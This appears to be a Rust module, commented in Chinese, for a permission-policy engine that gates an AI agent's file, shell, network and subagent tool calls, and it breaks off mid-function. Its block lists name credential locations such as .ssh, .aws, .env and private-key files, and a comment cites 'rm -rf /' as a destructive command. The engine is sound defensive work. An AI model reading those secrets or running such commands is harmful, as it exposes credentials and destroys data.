//! 可组合、可扩展的权限策略引擎与分级 Bypass 机制（`Functional Core`）。
//!
//! # 架构演进说明（相对早期单表规则的升级）
//! 本模块采用**策略链组合模式 + `Abstain` / `HardDeny` 语义**：
//! 1. **面向 [`Policy`] Trait 扩展**：新增任何安全护栏（路径保护、Shell 前缀白名单、成本限流、
//!    企业定制鉴权）只需实现 [`Policy`] Trait，不关心的工具返回 [`PolicyVerdict::Abstain`]，
//!    通过 [`PolicyEngine::push_policy`] / [`PolicyEngine::prepend_policy`] 即插即用；
//! 2. **完整上下文感知**：[`PolicyContext`] 传入工具入参 `input`、工作区根目录、沙箱启用状态
//!    与子代理标识，使策略能够精确检查具体参数（例如保护 `.env` 或放行 `cargo test`）；
//! 3. **分级 Bypass 与不可绕过硬红线**：配合 [`PolicyMode`] 区分“跳过人工弹窗（`BypassApprovals`）”
//!    与“全量跳过（`DangerouslyBypassAll`）”，同时确保 [`PolicyVerdict::HardDeny`] 硬红线在任何
//!    模式下均不可绕过。

use std::collections::{BTreeMap, BTreeSet, VecDeque};
use std::fmt;
use std::io::ErrorKind;
use std::path::{Component, Path, PathBuf};
use std::sync::Arc;

use medal_protocol::{CapabilityKind, PolicyDecision, PolicyMode, SessionId, ToolSpec};
use serde::{Deserialize, Serialize};
use serde_json::Value;

// =============================================================================
// 1. 策略端口抽象（Policy Port）与评估上下文
// =============================================================================

/// 传递给每条 [`Policy::evaluate`] 的只读上下文信息。
#[derive(Debug, Clone)]
pub struct PolicyContext<'a> {
    /// 所属会话 ID。
    pub session_id: SessionId,
    /// 当前会话的工作区根目录。
    pub workspace_root: &'a Path,
    /// 待评估工具的静态规格。
    pub spec: &'a ToolSpec,
    /// 本次工具调用的 JSON 入参。
    pub input: &'a Value,
    /// 是否正处于非交互的子代理（Subagent）执行环境中。
    pub is_subagent: bool,
    /// 是否启用了 OS 级安全沙箱。
    pub sandbox_enabled: bool,
}

/// 单条 [`Policy`] 返回的局部表态。
///
/// 设计意图：引入 `Abstain` 让每条策略只管自己专注的领域；引入 `HardDeny` 把“绝对红线”
/// 与“可由 Bypass 放行的常规拒绝”彻底分开。
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PolicyVerdict {
    /// 不属于本策略管辖范围，交由策略链下游决定。
    Abstain,
    /// 建议允许放行。
    Allow,
    /// 需要人工弹窗确认。
    Ask {
        /// 向操作员展示的审批理由。
        reason: String,
    },
    /// 常规策略拒绝（在 `DangerouslyBypassAll` 模式下允许被 Bypass）。
    Deny {
        /// 拒绝说明。
        reason: String,
    },
    /// 硬红线拒绝（即便开启 `DangerouslyBypassAll` 或授予会话放行也绝不妥协）。
    HardDeny {
        /// 硬性禁止说明。
        reason: String,
    },
}

/// [`PolicyEngine::evaluate`] 返回的完整评估结果（含审计溯源字段）。
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PolicyEvaluation {
    /// 最终生效的协议决策（`Allow` / `Ask` / `Deny`）。
    pub decision: PolicyDecision,
    /// 做出或覆盖最终判定的策略/模式名称（例如 `"protected-paths"`、`"mode:bypass_approvals"`）。
    pub matched_policy: String,
    /// 是否因为当前 [`PolicyMode`] 跳过了原本的 `Ask` 或软 `Deny`。
    pub bypassed: bool,
}

/// 可插拔策略扩展端口：任意自定义权限检查器只需实现此 Trait 即可接入 [`PolicyEngine`]。
pub trait Policy: Send + Sync {
    /// 策略唯一可读名称（写入审计日志与 [`PolicyEvaluation::matched_policy`]）。
    fn name(&self) -> &str;

    /// 根据完整的 [`PolicyContext`] 同步给出局部表态。
    fn evaluate(&self, ctx: &PolicyContext<'_>) -> PolicyVerdict;
}

// =============================================================================
// 2. 声明式规则配置与内置原子策略实现
// =============================================================================

/// 单条 [`PolicyRule`] 配置的处置动作。
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum PolicyAction {
    /// 直接允许执行。
    Allow,
    /// 暂停并征询人类确认。
    Ask,
    /// 拒绝并将原因反馈给模型（当 `hard_deny` 为 `true` 时升级为不可绕过的硬红线）。
    Deny,
}

/// 声明式权限匹配规则，支持按工具名 Glob 模式与/或 [`CapabilityKind`] 组合匹配。
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PolicyRule {
    /// 规则唯一标识（用于审计与配置排查）。
    pub id: String,
    /// 可选工具名 Glob 匹配模式（支持 `*` 与 `?`，零正则依赖）。
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub tool_pattern: Option<String>,
    /// 可选安全能力类匹配条件。
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub capability: Option<CapabilityKind>,
    /// 命中规则后的策略动作。
    pub action: PolicyAction,
    /// 当 `action == PolicyAction::Deny` 时，是否升级为不可被 Bypass 绕过的 [`PolicyVerdict::HardDeny`]。
    #[serde(default)]
    pub hard_deny: bool,
    /// 可选说明文本，将在 `Ask` 或 `Deny` 时展示给用户/模型。
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reason: Option<String>,
}

impl PolicyRule {
    /// 当规则中配置的全部筛选条件都满足时返回 `true`（逻辑与关系）。
    pub fn matches(&self, spec: &ToolSpec) -> bool {
        if let Some(cap) = self.capability
            && cap != spec.capability
        {
            return false;
        }
        if let Some(pattern) = &self.tool_pattern
            && !glob_match(pattern, &spec.name)
        {
            return false;
        }
        true
    }
}

/// 可序列化（如写入 TOML 配置文件）的声明式规则配置。
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PolicyConfig {
    /// 有序策略规则列表。
    pub rules: Vec<PolicyRule>,
    /// 未命中任何策略且链上全部策略均返回 `Abstain` 时的兜底动作。
    pub default_action: PolicyAction,
}

impl Default for PolicyConfig {
    fn default() -> Self {
        Self::safe_defaults()
    }
}

impl PolicyConfig {
    /// 生产安全默认预设：只读与纯计算工具自动放行，写文件/执行命令/网络/MCP/子代理全部提示确认。
    pub fn safe_defaults() -> Self {
        Self {
            rules: vec![
                PolicyRule {
                    id: "allow-pure".to_owned(),
                    tool_pattern: None,
                    capability: Some(CapabilityKind::Pure),
                    action: PolicyAction::Allow,
                    hard_deny: false,
                    reason: None,
                },
                PolicyRule {
                    id: "allow-fs-read".to_owned(),
                    tool_pattern: None,
                    capability: Some(CapabilityKind::FsRead),
                    action: PolicyAction::Allow,
                    hard_deny: false,
                    reason: None,
                },
                PolicyRule {
                    id: "ask-fs-write".to_owned(),
                    tool_pattern: None,
                    capability: Some(CapabilityKind::FsWrite),
                    action: PolicyAction::Ask,
                    hard_deny: false,
                    reason: Some("File modification requires operator approval".to_owned()),
                },
                PolicyRule {
                    id: "ask-process-exec".to_owned(),
                    tool_pattern: None,
                    capability: Some(CapabilityKind::ProcessExec),
                    action: PolicyAction::Ask,
                    hard_deny: false,
                    reason: Some("Shell/process execution requires operator approval".to_owned()),
                },
                PolicyRule {
                    id: "ask-network".to_owned(),
                    tool_pattern: None,
                    capability: Some(CapabilityKind::Network),
                    action: PolicyAction::Ask,
                    hard_deny: false,
                    reason: Some("Outbound network access requires operator approval".to_owned()),
                },
                PolicyRule {
                    id: "ask-mcp-external".to_owned(),
                    tool_pattern: None,
                    capability: Some(CapabilityKind::McpExternal),
                    action: PolicyAction::Ask,
                    hard_deny: false,
                    reason: Some("External MCP tool call requires operator approval".to_owned()),
                },
                PolicyRule {
                    id: "ask-subagent".to_owned(),
                    tool_pattern: None,
                    capability: Some(CapabilityKind::Subagent),
                    action: PolicyAction::Ask,
                    hard_deny: false,
                    reason: Some("Spawning a child subagent requires operator approval".to_owned()),
                },
            ],
            default_action: PolicyAction::Ask,
        }
    }

    /// 全放行规则配置（建议配合 `ProtectedPathPolicy` 等硬红线使用）。
    pub fn allow_all() -> Self {
        Self {
            rules: Vec::new(),
            default_action: PolicyAction::Allow,
        }
    }
}

/// 将静态 [`PolicyRule`] 列表包装为标准 [`Policy`] 实现，保证现有声明式配置平滑融入策略链。
#[derive(Debug, Clone)]
pub struct RulePolicy {
    rules: Vec<PolicyRule>,
}

impl RulePolicy {
    /// 基于有序规则列表构造 [`RulePolicy`]。
    pub const fn new(rules: Vec<PolicyRule>) -> Self {
        Self { rules }
    }

    /// 只读查看规则列表。
    pub fn rules(&self) -> &[PolicyRule] {
        &self.rules
    }
}

impl Policy for RulePolicy {
    fn name(&self) -> &'static str {
        "rule-policy"
    }

    fn evaluate(&self, ctx: &PolicyContext<'_>) -> PolicyVerdict {
        // 优先检查带 hard_deny 标记的禁止规则
        if let Some(rule) = self
            .rules
            .iter()
            .find(|r| r.action == PolicyAction::Deny && r.hard_deny && r.matches(ctx.spec))
        {
            return PolicyVerdict::HardDeny {
                reason: rule.reason.clone().unwrap_or_else(|| {
                    format!("tool '{}' hard-denied by rule '{}'", ctx.spec.name, rule.id)
                }),
            };
        }

        // 其次检查普通 Deny 规则
        if let Some(rule) = self
            .rules
            .iter()
            .find(|r| r.action == PolicyAction::Deny && r.matches(ctx.spec))
        {
            return PolicyVerdict::Deny {
                reason: rule.reason.clone().unwrap_or_else(|| {
                    format!("tool '{}' denied by rule '{}'", ctx.spec.name, rule.id)
                }),
            };
        }

        // 最后按顺序匹配第一条 Allow / Ask 规则，未命中则返回 Abstain 交给后续策略
        if let Some(rule) = self.rules.iter().find(|r| r.matches(ctx.spec)) {
            return match rule.action {
                PolicyAction::Allow => PolicyVerdict::Allow,
                PolicyAction::Ask => PolicyVerdict::Ask {
                    reason: rule.reason.clone().unwrap_or_else(|| {
                        format!(
                            "tool '{}' requires approval (rule '{}')",
                            ctx.spec.name, rule.id
                        )
                    }),
                },
                PolicyAction::Deny => PolicyVerdict::Deny {
                    reason: rule.reason.clone().unwrap_or_else(|| {
                        format!("tool '{}' denied by rule '{}'", ctx.spec.name, rule.id)
                    }),
                },
            };
        }

        PolicyVerdict::Abstain
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum WorktreeGitProtection {
    Disabled,
    BlockAll,
    BlockSensitiveMetadata,
}

/// 敏感文件与密钥路径保护策略：检查文件操作入参，防止篡改 `.env`、私钥、凭据目录、`.medal.toml` 与 `.git`（含 worktree `gitdir`/`commondir`），并对敏感凭据读取要求人工审批。
#[derive(Debug, Clone)]
pub struct ProtectedPathPolicy {
    patterns: Vec<String>,
    ask_read_patterns: Vec<String>,
    protect_reads: bool,
    hard_deny: bool,
    case_insensitive: bool,
    worktree_git_protection: WorktreeGitProtection,
}

const DEFAULT_CREDENTIAL_READ_PATTERNS: &[&str] = &[
    ".env",
    ".env.*",
    "*/.env",
    "*/.env.*",
    "*.pem",
    "*.key",
    "id_rsa",
    "id_ed25519",
    "id_ecdsa",
    "id_dsa",
    ".ssh",
    ".ssh/*",
    "*/.ssh",
    "*/.ssh/*",
    ".aws",
    ".aws/*",
    "*/.aws",
    "*/.aws/*",
    ".npmrc",
    "*/.npmrc",
    ".git-credentials",
    "*/.git-credentials",
    ".kube",
    "*/.kube",
    ".kube/config",
    "*/.kube/config",
    ".kube/*",
    "*/.kube/*",
    ".netrc",
    "*/.netrc",
    ".pgpass",
    "*/.pgpass",
];

fn default_credential_read_ask_patterns() -> Vec<String> {
    DEFAULT_CREDENTIAL_READ_PATTERNS
        .iter()
        .map(|pat| (*pat).to_owned())
        .collect()
}

/// 判断给定路径是否命中默认敏感凭据读取保护规则（如 `.env`、私钥、`.ssh`、`.aws`、`.kube`、`.npmrc` 等）。
///
/// 供文件遍历/检索工具在递归扫描目录时默认跳过敏感凭据文件，与 [`ProtectedPathPolicy`]
/// 的凭据读取保护规则保持单一事实来源。
pub fn is_protected_credential_path(path: &Path) -> bool {
    let (rel_path, file_name) = extract_rel_and_name(path);
    let rel_lower = rel_path.to_lowercase();
    let file_lower = file_name.to_lowercase();
    DEFAULT_CREDENTIAL_READ_PATTERNS.iter().any(|pattern| {
        glob_match(pattern, &rel_lower)
            || (!file_lower.is_empty() && glob_match(pattern, &file_lower))
    })
}

impl ProtectedPathPolicy {
    /// 自定义路径保护模式列表（默认开启大小写不敏感匹配以兼容 macOS/Windows 文件系统）。
    pub const fn new(patterns: Vec<String>, protect_reads: bool, hard_deny: bool) -> Self {
        Self {
            patterns,
            ask_read_patterns: Vec::new(),
            protect_reads,
            hard_deny,
            case_insensitive: true,
            worktree_git_protection: WorktreeGitProtection::Disabled,
        }
    }

    /// 配置是否执行大小写不敏感路径匹配。
    #[must_use]
    pub const fn with_case_insensitive(mut self, case_insensitive: bool) -> Self {
        self.case_insensitive = case_insensitive;
        self
    }

    /// 生产默认写入保护：以不可绕过的 [`PolicyVerdict::HardDeny`] 保护 `.env`、证书私钥、`.medal.toml`、
    /// `.npmrc`、`.aws`、`.kube`、`.ssh`、`.cargo/config*`、完整 `.git` 目录与 worktree `gitdir`/`commondir`，
    /// 并对敏感凭据文件的读取返回 [`PolicyVerdict::Ask`]。
    pub fn default_write_protection() -> Self {
        Self {
            patterns: vec![
                ".env".to_owned(),
                ".env.*".to_owned(),
                "*.pem".to_owned(),
                "*.key".to_owned(),
                ".medal.toml".to_owned(),
                "*/.medal.toml".to_owned(),
                ".npmrc".to_owned(),
                "*/.npmrc".to_owned(),
                ".aws".to_owned(),
                ".aws/*".to_owned(),
                "*/.aws".to_owned(),
                "*/.aws/*".to_owned(),
                ".kube".to_owned(),
                ".kube/*".to_owned(),
                "*/.kube".to_owned(),
                "*/.kube/*".to_owned(),
                ".ssh".to_owned(),
                ".ssh/*".to_owned(),
                "*/.ssh".to_owned(),
                "*/.ssh/*".to_owned(),
                ".git-credentials".to_owned(),
                "*/.git-credentials".to_owned(),
                ".git".to_owned(),
                ".git/*".to_owned(),
                "*/.git".to_owned(),
                "*/.git/*".to_owned(),
                ".cargo/config".to_owned(),
                ".cargo/config.toml".to_owned(),
                "*/.cargo/config".to_owned(),
                "*/.cargo/config.toml".to_owned(),
                "id_rsa".to_owned(),
                "id_ed25519".to_owned(),
                "id_ecdsa".to_owned(),
                "id_dsa".to_owned(),
            ],
            ask_read_patterns: default_credential_read_ask_patterns(),
            protect_reads: false,
            hard_deny: true,
            case_insensitive: true,
            worktree_git_protection: WorktreeGitProtection::BlockAll,
        }
    }

    /// 允许常规 `.git` 操作（如 `git commit` / `git checkout`）时的写入保护：
    /// 保留 `.env`、私钥、`.medal.toml`、`.npmrc`、`.aws`、`.kube`、`.ssh`、`.cargo/config*`、
    /// `.git` 自身以及 `.git/hooks`、`.git/config`、`.git/config.worktree`、`.git/info/attributes`
    /// 与子模块/工作树配置/钩子/`commondir`/`gitdir` 为不可绕过的 [`PolicyVerdict::HardDeny`]，
    /// 并对敏感凭据读取返回 [`PolicyVerdict::Ask`]。
    pub fn default_write_protection_allowing_git() -> Self {
        Self {
            patterns: vec![
                ".env".to_owned(),
                ".env.*".to_owned(),
                "*.pem".to_owned(),
                "*.key".to_owned(),
                ".medal.toml".to_owned(),
                "*/.medal.toml".to_owned(),
                ".npmrc".to_owned(),
                "*/.npmrc".to_owned(),
                ".aws".to_owned(),
                ".aws/*".to_owned(),
                "*/.aws".to_owned(),
                "*/.aws/*".to_owned(),
                ".kube".to_owned(),
                ".kube/*".to_owned(),
                "*/.kube".to_owned(),
                "*/.kube/*".to_owned(),
                ".ssh".to_owned(),
                ".ssh/*".to_owned(),
                "*/.ssh".to_owned(),
                "*/.ssh/*".to_owned(),
                ".git-credentials".to_owned(),
                "*/.git-credentials".to_owned(),
                ".git".to_owned(),
                "*/.git".to_owned(),
                ".git/hooks".to_owned(),
                ".git/hooks/*".to_owned(),
                "*/.git/hooks".to_owned(),
                "*/.git/hooks/*".to_owned(),
                ".git/config".to_owned(),
                "*/.git/config".to_owned(),
                ".git/config.worktree".to_owned(),
                "*/.git/config.worktree".to_owned(),
                ".git/info/attributes".to_owned(),
                "*/.git/info/attributes".to_owned(),
                ".git/modules/*/hooks".to_owned(),
                ".git/modules/*/hooks/*".to_owned(),
                "*/.git/modules/*/hooks".to_owned(),
                "*/.git/modules/*/hooks/*".to_owned(),
                ".git/modules/*/config".to_owned(),
                "*/.git/modules/*/config".to_owned(),
                ".git/worktrees/*/hooks".to_owned(),
                ".git/worktrees/*/hooks/*".to_owned(),
                "*/.git/worktrees/*/hooks".to_owned(),
                "*/.git/worktrees/*/hooks/*".to_owned(),
                ".git/worktrees/*/config.worktree".to_owned(),
                "*/.git/worktrees/*/config.worktree".to_owned(),
                ".git/worktrees/*/commondir".to_owned(),
                "*/.git/worktrees/*/commondir".to_owned(),
                ".git/worktrees/*/gitdir".to_owned(),
                "*/.git/worktrees/*/gitdir".to_owned(),
                ".cargo/config".to_owned(),
                ".cargo/config.toml".to_owned(),
                "*/.cargo/config".to_owned(),
                "*/.cargo/config.toml".to_owned(),
                "id_rsa".to_owned(),
                "id_ed25519".to_owned(),
                "id_ecdsa".to_owned(),
                "id_dsa".to_owned(),
            ],
            ask_read_patterns: default_credential_read_ask_patterns(),
            protect_reads: false,
            hard_deny: true,
            case_insensitive: true,
            worktree_git_protection: WorktreeGitProtection::BlockSensitiveMetadata,
        }
    }
}

impl Policy for ProtectedPathPolicy {
    fn name(&self) -> &'static str {
        "protected-paths"
    }

    fn evaluate(&self, ctx: &PolicyContext<'_>) -> PolicyVerdict {
        match ctx.spec.capability {
            CapabilityKind::FsWrite => {
                let worktree_dirs = match self.worktree_git_protection {
                    WorktreeGitProtection::Disabled => Vec::new(),
                    WorktreeGitProtection::BlockAll
                    | WorktreeGitProtection::BlockSensitiveMetadata => {
                        resolve_worktree_git_dirs(ctx.workspace_root)
                    }
                };
                let allow_regular_git_writes =
                    self.worktree_git_protection == WorktreeGitProtection::BlockSensitiveMetadata;
                for raw_path in extract_candidate_paths(ctx.input) {
                    let variants = normalize_path_variants(raw_path, ctx.workspace_root);
                    for (rel_path, file_name) in &variants {
                        for pattern in &self.patterns {
                            if self.matches_pattern(pattern, rel_path, file_name) {
                                let reason = format!(
                                    "access to protected path '{raw_path}' (matched '{pattern}') is blocked"
                                );
                                return if self.hard_deny {
                                    PolicyVerdict::HardDeny { reason }
                                } else {
                                    PolicyVerdict::Deny { reason }
                                };
                            }
                        }
                    }
                    if !worktree_dirs.is_empty()
                        && let Some(label) = matches_worktree_git_dir(
                            raw_path,
                            ctx.workspace_root,
                            &worktree_dirs,
                            allow_regular_git_writes,
                        )
                    {
                        let reason = format!(
                            "write to protected git worktree path '{raw_path}' ({label}) is blocked"
                        );
                        return if self.hard_deny {
                            PolicyVerdict::HardDeny { reason }
                        } else {
                            PolicyVerdict::Deny { reason }
                        };
                    }
                }
                PolicyVerdict::Abstain
            }
            CapabilityKind::FsRead => {
                if self.protect_reads {
                    for raw_path in extract_candidate_paths(ctx.input) {
                        let variants = normalize_path_variants(raw_path, ctx.workspace_root);
                        for (rel_path, file_name) in &variants {
                            for pattern in &self.patterns {
                                if self.matches_pattern(pattern, rel_path, file_name) {
                                    let reason = format!(
                                        "access to protected path '{raw_path}' (matched '{pattern}') is blocked"
                                    );
                                    return if self.hard_deny {
                                        PolicyVerdict::HardDeny { reason }
                                    } else {
                                        PolicyVerdict::Deny { reason }
                                    };
                                }
                            }
                        }
                    }
                    return PolicyVerdict::Abstain;
                }
                if self.ask_read_patterns.is_empty() {
                    return PolicyVerdict::Abstain;
                }
                for raw_path in extract_candidate_paths(ctx.input) {
                    let variants = normalize_path_variants(raw_path, ctx.workspace_root);
                    for (rel_path, file_name) in &variants {
                        for pattern in &self.ask_read_patterns {
                            if self.matches_pattern(pattern, rel_path, file_name) {
                                return PolicyVerdict::Ask {
                                    reason: format!(
                                        "reading sensitive credential path '{raw_path}' (matched '{pattern}') requires operator approval"
                                    ),
                                };
                            }
                        }
                    }
                }
                PolicyVerdict::Abstain
            }
            _ => PolicyVerdict::Abstain,
        }
    }
}

impl ProtectedPathPolicy {
    fn matches_pattern(&self, pattern: &str, rel_path: &str, file_name: &str) -> bool {
        if self.case_insensitive {
            let pat_lower = pattern.to_lowercase();
            let rel_lower = rel_path.to_lowercase();
            if glob_match(&pat_lower, &rel_lower) {
                return true;
            }
            if !file_name.is_empty() {
                let file_lower = file_name.to_lowercase();
                return glob_match(&pat_lower, &file_lower);
            }
            false
        } else {
            glob_match(pattern, rel_path)
                || (!file_name.is_empty() && glob_match(pattern, file_name))
        }
    }
}

/// Shell 命令前缀与危险模式策略：根据 `input["command"]` 精准放行安全命令或拦截高危指令。
#[derive(Debug, Clone)]
pub struct ShellPrefixPolicy {
    hard_deny_patterns: Vec<String>,
    deny_patterns: Vec<String>,
    allow_prefixes: Vec<String>,
}

impl ShellPrefixPolicy {
    /// 构造自定义 Shell 策略。
    pub const fn new(
        hard_deny_patterns: Vec<String>,
        deny_patterns: Vec<String>,
        allow_prefixes: Vec<String>,
    ) -> Self {
        Self {
            hard_deny_patterns,
            deny_patterns,
            allow_prefixes,
        }
    }

    /// 常见本地研发安全预设：基于词法与命令语义硬拦截毁灭性命令，自动放行只读 Git 查询与常规 Cargo 检查测试命令。
    pub fn safe_dev_defaults() -> Self {
        Self {
            // 不再使用原始字符串子串硬拦截，避免误杀 `git commit -m "rm -rf /"` 或 `rg "mkfs."`；
            // 所有破坏性检测统一由词法解析后的 `detect_destructive_shell_command` 在命令位执行。
            hard_deny_patterns: Vec::new(),
            deny_patterns: Vec::new(),
            allow_prefixes: vec![
                "cargo test".to_owned(),
                "cargo check".to_owned(),
                "cargo clippy".to_owned(),
                "git status".to_owned(),
                "git diff".to_owned(),
                "git log".to_owned(),
                "git show".to_owned(),
            ],
        }
    }
}

impl Policy for ShellPrefixPolicy {
    fn name(&self) -> &'static str {
        "shell-prefix"
    }

    fn evaluate(&self, ctx: &PolicyContext<'_>) -> PolicyVerdict {
        if ctx.spec.capability != CapabilityKind::ProcessExec {
            return PolicyVerdict::Abstain;
        }
        let Some(raw_cmd) = ctx.input.get("command").and_then(Value::as_str) else {
            return PolicyVerdict::Abstain;
        };
        let cmd = raw_cmd.trim();
        let normalized_cmd = collapse_whitespace(cmd);

        let parsed = tokenize_shell_command(raw_cmd);
        if let Some(reason) = detect_destructive_shell_command(&parsed) {
            return PolicyVerdict::HardDeny { reason };
        }

        for pattern in &self.hard_deny_patterns {
            for segment in &parsed.segments {
                let seg_cmd = segment.words.join(" ");
                if glob_match(pattern, &seg_cmd) {
                    return PolicyVerdict::HardDeny {
                        reason: format!("command matches hard-deny pattern '{pattern}'"),
                    };
                }
            }
        }

        for pattern in &self.deny_patterns {
            if glob_match(pattern, cmd) || glob_match(pattern, &normalized_cmd) {
                return PolicyVerdict::Deny {
                    reason: format!("command matches deny pattern '{pattern}'"),
                };
            }
        }

        // 显式请求联网执行时绝不因安全命令前缀而跳过网络审批
        if ctx.input.get("allow_network").and_then(Value::as_bool) == Some(true) {
            return PolicyVerdict::Abstain;
        }

        // 仅接受单一简单命令且不含引号、元字符、重定向、变量展开、注释、通配符或非 ASCII 空白的字面量词。
        if parsed.is_simple_unquoted_literal()
            && self
                .allow_prefixes
                .iter()
                .any(|prefix| matches_command_prefix(&normalized_cmd, prefix))
            && allowed_dev_arguments(&parsed.segments[0].words)
        {
            // cargo 命令会执行项目内 build.rs / proc-macro / 测试二进制，
            // 未启用 OS 沙箱时绝不自动放行，必须交由人工确认。
            let is_cargo = parsed.segments[0]
                .words
                .first()
                .and_then(|w| w.rsplit('/').next())
                == Some("cargo");
            if is_cargo && !ctx.sandbox_enabled {
                return PolicyVerdict::Abstain;
            }
            return PolicyVerdict::Allow;
        }

        PolicyVerdict::Abstain
    }
}

/// 禁止子代理（Subagent）嵌套派生新子代理的硬红线策略，防止无限递归与权限失控。
#[derive(Debug, Clone, Copy, Default)]
pub struct DenyNestedSubagentPolicy;

impl Policy for DenyNestedSubagentPolicy {
    fn name(&self) -> &'static str {
        "deny-nested-subagent"
    }

    fn evaluate(&self, ctx: &PolicyContext<'_>) -> PolicyVerdict {
        if ctx.is_subagent && ctx.spec.capability == CapabilityKind::Subagent {
            PolicyVerdict::HardDeny {
                reason: "nested subagent spawning is disabled".to_owned(),
            }
        } else {
            PolicyVerdict::Abstain
        }
    }
}

/// 将只读调研子代理硬性限制在 `Pure | FsRead` 能力边界内，保证并行子代理零文件写竞争。
#[derive(Debug, Clone, Copy, Default)]
pub struct ReadOnlySubagentPolicy;

impl Policy for ReadOnlySubagentPolicy {
    fn name(&self) -> &'static str {
        "read-only-subagent"
    }

    fn evaluate(&self, ctx: &PolicyContext<'_>) -> PolicyVerdict {
        if ctx.is_subagent
            && !matches!(
                ctx.spec.capability,
                CapabilityKind::Pure | CapabilityKind::FsRead
            )
        {
            PolicyVerdict::HardDeny {
                reason: "read-only subagent can only use read-only or pure tools".to_owned(),
            }
        } else {
            PolicyVerdict::Abstain
        }
    }
}

// =============================================================================
// 3. 组合式 PolicyEngine（策略链归并 + Bypass + 子代理收紧）
// =============================================================================

/// 可组合的会话级权限策略引擎：按确定性优先级归并策略链、运行模式（Bypass）与会话放行表。
#[derive(Clone)]
pub struct PolicyEngine {
    policies: Vec<Arc<dyn Policy>>,
    mode: PolicyMode,
    default_action: PolicyAction,
    session_approved_tools: BTreeSet<String>,
    session_approved_patterns: BTreeMap<String, BTreeSet<String>>,
    /// 子代理等非交互环境下置为 `true`，将任何残留 `Ask` 强制转为 `Deny`，防止无人响应卡死。
    non_interactive: bool,
}

impl fmt::Debug for PolicyEngine {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        let policy_names: Vec<&str> = self.policies.iter().map(|p| p.name()).collect();
        f.debug_struct("PolicyEngine")
            .field("policies", &policy_names)
            .field("mode", &self.mode)
            .field("default_action", &self.default_action)
            .field("session_approved_tools", &self.session_approved_tools)
            .field("session_approved_patterns", &self.session_approved_patterns)
            .field("non_interactive", &self.non_interactive)
            .finish_non_exhaustive()
    }
}

impl PolicyEngine {
    /// 基于静态 [`PolicyConfig`] 构造策略引擎（默认注册一条 [`RulePolicy`]）。
    pub fn new(config: PolicyConfig) -> Self {
        Self {
            policies: vec![Arc::new(RulePolicy::new(config.rules))],
            mode: PolicyMode::Standard,
            default_action: config.default_action,
            session_approved_tools: BTreeSet::new(),
            session_approved_patterns: BTreeMap::new(),
            non_interactive: false,
        }
    }

    /// 构造带生产安全默认策略链的引擎：前置 [`ProtectedPathPolicy`] 硬保护 + 默认 [`RulePolicy`]。
    pub fn safe_defaults() -> Self {
        let defaults = PolicyConfig::safe_defaults();
        Self {
            policies: vec![
                Arc::new(ProtectedPathPolicy::default_write_protection()),
                Arc::new(RulePolicy::new(defaults.rules)),
            ],
            mode: PolicyMode::Standard,
            default_action: defaults.default_action,
            session_approved_tools: BTreeSet::new(),
            session_approved_patterns: BTreeMap::new(),
            non_interactive: false,
        }
    }

    /// 链式设置初始 [`PolicyMode`]（支持配置化开启 Bypass 或 `AutoEdit`）。
    #[must_use]
    pub fn with_mode(mut self, mode: PolicyMode) -> Self {
        self.mode = mode;
        self
    }

    /// 在策略链末尾追加一条自定义 [`Policy`]（适合补充兜底或细分放行策略）。
    pub fn push_policy(&mut self, policy: Arc<dyn Policy>) {
        self.policies.push(policy);
    }

    /// 在策略链头部前置一条高优先级 [`Policy`]（适合注入硬红线护栏或覆盖默认判断）。
    pub fn prepend_policy(&mut self, policy: Arc<dyn Policy>) {
        self.policies.insert(0, policy);
    }

    /// 返回当前生效的 [`PolicyMode`]。
    pub const fn mode(&self) -> PolicyMode {
        self.mode
    }

    /// 动态切换策略模式（返回切换前的旧模式，便于运行时写入审计日志与发射事件）。
    pub fn set_mode(&mut self, mode: PolicyMode) -> PolicyMode {
        std::mem::replace(&mut self.mode, mode)
    }

    /// 只读查看当前会话通过 `ApproveForSession` 授予的放行工具集合。
    pub const fn session_approved_tools(&self) -> &BTreeSet<String> {
        &self.session_approved_tools
    }

    /// 只读查看当前会话通过 `ApprovePatternForSession` 授予的细粒度作用域模式集合。
    pub const fn session_approved_patterns(&self) -> &BTreeMap<String, BTreeSet<String>> {
        &self.session_approved_patterns
    }

    /// 清空全部会话级放行授权（含工具级与模式级）并返回清理的总条目数。
    pub fn clear_session_approvals(&mut self) -> usize {
        let tool_count = self.session_approved_tools.len();
        let pattern_count: usize = self
            .session_approved_patterns
            .values()
            .map(BTreeSet::len)
            .sum();
        self.session_approved_tools.clear();
        self.session_approved_patterns.clear();
        tool_count + pattern_count
    }

    /// 记录操作员针对某工具授出的 `ApproveForSession` 会话级放行许可。
    ///
    /// 注意：`HardDeny` 与普通 `Deny` 优先级仍高于会话级放行。
    pub fn approve_for_session(&mut self, tool_name: impl Into<String>) {
        self.session_approved_tools.insert(tool_name.into());
    }

    /// 记录操作员针对某工具授出的细粒度会话级作用域放行许可（例如 `shell_exec` 仅放行 `"cargo test *"`）。
    ///
    /// 拒绝空白或无约束通配符（如 `"*"`）模式，防止误退化为全放行；返回是否有效记录。
    pub fn approve_pattern_for_session(
        &mut self,
        tool_name: impl Into<String>,
        pattern: impl Into<String>,
    ) -> bool {
        let cleaned = collapse_whitespace(pattern.into().trim());
        if !is_valid_session_approval_pattern(&cleaned) {
            return false;
        }
        self.session_approved_patterns
            .entry(tool_name.into())
            .or_default()
            .insert(cleaned);
        true
    }

    /// 综合所有注册策略、会话授权、[`PolicyMode`] 与非交互约束，得出最终 [`PolicyEvaluation`]。
    pub fn evaluate(&self, ctx: &PolicyContext<'_>) -> PolicyEvaluation {
        let mut first_deny: Option<(String, String)> = None;
        let mut first_verdict: Option<(String, PolicyVerdict)> = None;

        for policy in &self.policies {
            let verdict = policy.evaluate(ctx);
            match verdict {
                PolicyVerdict::Abstain => {}
                // 1. 硬红线无条件立即拒绝，任何 Bypass 或会话放行均不可越过。
                PolicyVerdict::HardDeny { reason } => {
                    return PolicyEvaluation {
                        decision: PolicyDecision::Deny { reason },
                        matched_policy: policy.name().to_owned(),
